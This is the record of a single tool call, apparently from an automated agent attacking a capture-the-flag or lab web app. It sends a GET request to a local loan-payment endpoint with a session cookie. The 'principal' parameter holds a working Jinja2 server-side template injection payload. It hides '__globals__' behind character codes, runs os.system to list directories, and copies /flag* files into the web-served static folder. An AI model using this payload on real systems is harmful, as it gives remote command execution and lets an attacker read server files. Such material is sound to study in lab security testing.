# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI"},"max-body-size":300,"max-requests":10,"method":"GET","query":{"payment":"100","principal":"{{params(p)}}","term":"60"},"timeout":20,"url":"http://127.0.0.1:32971/total_loan_payments","variables":{"p":["{% set x = lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"system\")(\"ls -la / /app 2\u003e/dev/null \u003e static/ls.txt; cat /flag* /app/flag* 2\u003e/dev/null \u003e static/o.txt\") %}1"]}},"identifier":"write_flag_to_static"}
```

